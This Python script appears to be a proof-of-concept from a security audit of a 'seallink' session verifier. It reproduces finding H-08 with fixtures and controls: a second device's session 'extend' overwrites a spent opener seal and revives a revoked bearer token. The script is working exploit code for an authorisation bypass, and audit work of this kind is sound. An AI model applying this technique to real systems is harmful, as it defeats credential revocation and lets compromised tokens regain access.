#!/usr/bin/env python3
"""PoC H-08 (HIGH): `verify_session_open(op="extend")` Overwrites Revoked `opener_auth_seal`,
Resurrecting Compromised/Halted Bearer Token (D19-DEC-8C bypass).

When `recipient.mode == "name"` with enrolled `sets.auth` devices `[K1 (seal1), K2 (seal2)]`:
  1. K1 opens session S -> bearer token T issued, `opener_auth_seal = seal1` persisted.
  2. K1 / T is compromised -> owner spends `seal1` in mempool.
  3. `verify_bearer_session(T)` immediately halts (`SESSION_INVALID`) & persists durable `SEAL_SPENT` closure (Negative control).
  4. Another device K2 (`seal2` still live) calls `verify_session_open(op="extend", session_id=S)`.
  5. `verify_session_open` NEVER checks whether `existing["opener_auth_seal"]` is closed/spent and
     overwrites `opener_auth_seal = seal2` (`seallink_verifier.py:14227-14231`, `1397-1398`).
  6. Compromised bearer token T is RESURRECTED and admitted by `verify_bearer_session(T)` (Positive control)!

Refs:
  - tools/seallink_verifier.py:1397-1398, 14180-14231, 14728-14740
  - spec/SPEC-06-grants-and-delegation.md:180-181

Exit 0 iff reproduced (with positive and negative controls).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _iss_digest(g_env: dict) -> str:
    gp = g_env["payload"]
    prep: dict = {
        "genesis": gp["genesis"],
        "grant_content_addr": sl.content_addr(g_env),
        "grant_id": sl.object_id(gp),
        "type": "seallink-issuance/1",
    }
    if "contract_id" in gp:
        prep["contract_id"] = gp["contract_id"]
    return sl.tagged_hash("seallink-issuance/1", sl.jcs_encode(prep)).hex()


def main() -> int:
    v = sv.Tier1Verifier(enabled_modules={"core", "bearer-sessions"}, require_jsonschema=True)
    fx = rm._base_invocation_fixture()
    now0 = fx["chain"]["now"]

    ag_own = rm._kp("poc-h08-ag-own")
    ag_pol = {"kind": "key", "pk": ag_own["comp"]}
    ag_reg = {"txid": rm._h32("poc-h08-ag-reg"), "vout": 0}

    k1 = fx["_keys"]["agent_req"]
    k2 = rm._kp("poc-h08-k2")
    s1_pol = {"kind": "key", "pk": rm._kp("poc-h08-s1")["comp"]}
    s2_pol = {"kind": "key", "pk": rm._kp("poc-h08-s2")["comp"]}
    s1_tx = rm._h32("poc-h08-s1-tx")
    s2_tx = rm._h32("poc-h08-s2-tx")
    fx["chain"]["txs"][s1_tx] = {"confirmed_height": 749900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s1_pol)}}}
    fx["chain"]["txs"][s2_tx] = {"confirmed_height": 749900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(s2_pol)}}}

    auth_h, auth_pfs = rm.make_salted_auth_set(
        "id/agent-h08",
        [
            {"alg": "bip340", "key": k1["xonly"], "label": "dev-1", "seal": {"script_policy": s1_pol, "txid": s1_tx, "vout": 0}},
            {"alg": "bip340", "key": k2["xonly"], "label": "dev-2", "seal": {"script_policy": s2_pol, "txid": s2_tx, "vout": 0}},
        ],
    )
    ag_man = {"network": "main", "owner": "id/agent-h08", "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(auth_h)}}, "type": "seallink-manifest/1"}
    ag_man_h = sl.content_addr(ag_man)
    fx["chain"]["names"]["id/agent-h08"] = sv.make_name_history(
        "id/agent-h08", ag_reg, ag_pol, {"m": {"h": ag_man_h, "s": 1}}, first_height=748000, update_height=749000
    )

    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"mode": "name", "name": "id/agent-h08", "owner_policy": ag_pol, "registration": ag_reg}
    g_env = sl.sign_envelope(gp, [fx["_keys"]["alice_gr"]["sk"]])
    gid = sl.object_id(gp)
    itx = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    fx["chain"]["txs"][itx]["opreturn_hex"] = sl.encode_opreturn(0x01, _iss_digest(g_env)).hex()

    chain_live = sv.ChainView(rm.normalize_chain_fixture(copy.deepcopy(fx["chain"])))
    journal = sv.FencedJournal(rm._h32("poc-h08-j"), chain_scope=("main", rm.GENESIS_MAIN))
    manifests = {**fx["bundle"]["manifests"], ag_man_h: ag_man}

    # Step 1: K1 (seal1) opens session S
    so_open = sl.sign_envelope({
        "executor": {"key": fx["executor_cfg"]["key"], "name": fx["executor_cfg"]["name"]},
        "exp": now0 + 300, "genesis": rm.GENESIS_MAIN, "iat": now0 - 10, "network": "main",
        "nonce": rm._h32("poc-h08-n1"), "op": "open", "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "quotas": [], "slot_binding": "slot:h08", "type": "seallink-session-open/1",
    }, [k1["sk"]])
    r_open = v.verify_session_open(so_open, {"grants": [g_env], "manifests": manifests, "recipient_auth_proof": auth_pfs[0]}, chain_live, journal, fx["executor_cfg"])
    assert r_open.verdict == "ADMIT", r_open
    tok = r_open.details["bearer_token"]
    sid = r_open.details["session_id"]

    # Step 2: Spend seal1 in mempool -> Negative control: D19-DEC-8C fast-halts token T & writes SEAL_SPENT closure!
    ch_spent_d = copy.deepcopy(fx["chain"])
    sp_tx = rm._h32("poc-h08-s1-spent")
    ch_spent_d["txs"][s1_tx]["outputs"]["0"]["spent_by_txid"] = sp_tx
    ch_spent_d["txs"][sp_tx] = {"in_mempool": True, "inputs": [rm.make_policy_input(s1_tx, 0, s1_pol)], "outputs": {}}
    chain_spent = sv.ChainView(rm.normalize_chain_fixture(ch_spent_d))

    r_halted = v.verify_bearer_session(
        tok, "slot:h08", chain_spent, journal,
        grant_env=g_env, presented_manifests=manifests,
        action="mail/read", target="mailbox:id/alice:work",
        arguments={"folder": "Invoices", "message_id": "m1"},
        actual_message_meta={"folder": "Invoices"},
        executor_cfg=fx["executor_cfg"],
    )
    assert r_halted.verdict == "REFUSE" and r_halted.refusal_code == "SESSION_INVALID", r_halted
    print(f"[NEG] After K1's seal1 spent, token T halted immediately: {r_halted.verdict} {r_halted.refusal_code}")

    # Step 3: Positive control: Another device K2 (seal2) sends op="extend" on session_id=sid ->
    # overwrites opener_auth_seal from seal1 to seal2 and RESURRECTS the revoked bearer token T!
    so_ext = sl.sign_envelope({
        "executor": {"key": fx["executor_cfg"]["key"], "name": fx["executor_cfg"]["name"]},
        "exp": now0 + 600, "genesis": rm.GENESIS_MAIN, "iat": now0 - 5, "network": "main",
        "nonce": rm._h32("poc-h08-n2"), "op": "extend", "session_id": sid,
        "proof_path": [{"grant_id": gid, "issuance_txid": itx}],
        "quotas": [], "slot_binding": "slot:h08", "type": "seallink-session-open/1",
    }, [k2["sk"]])
    r_ext = v.verify_session_open(so_ext, {"grants": [g_env], "manifests": manifests, "recipient_auth_proof": auth_pfs[1]}, chain_spent, journal, fx["executor_cfg"])
    assert r_ext.verdict == "ADMIT", f"[POS] Expected extend to ADMIT on revoked-opener session, got {r_ext}"
    assert journal.sessions_by_id[sid]["opener_auth_seal"]["txid"] == s2_tx

    r_resurrected = v.verify_bearer_session(
        tok, "slot:h08", chain_spent, journal,
        grant_env=g_env, presented_manifests=manifests,
        action="mail/read", target="mailbox:id/alice:work",
        arguments={"folder": "Invoices", "message_id": "m2"},
        actual_message_meta={"folder": "Invoices"},
        executor_cfg=fx["executor_cfg"],
    )
    assert r_resurrected.verdict == "ADMIT", f"[POS] Expected revoked bearer token T to resurrect, got {r_resurrected}"
    print(f"[POS] K2 extend overwrote opener_auth_seal (seal1 -> seal2) & RESURRECTED revoked bearer token T: {r_resurrected.verdict}")

    print("PASS: H-08 reproduced cleanly.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
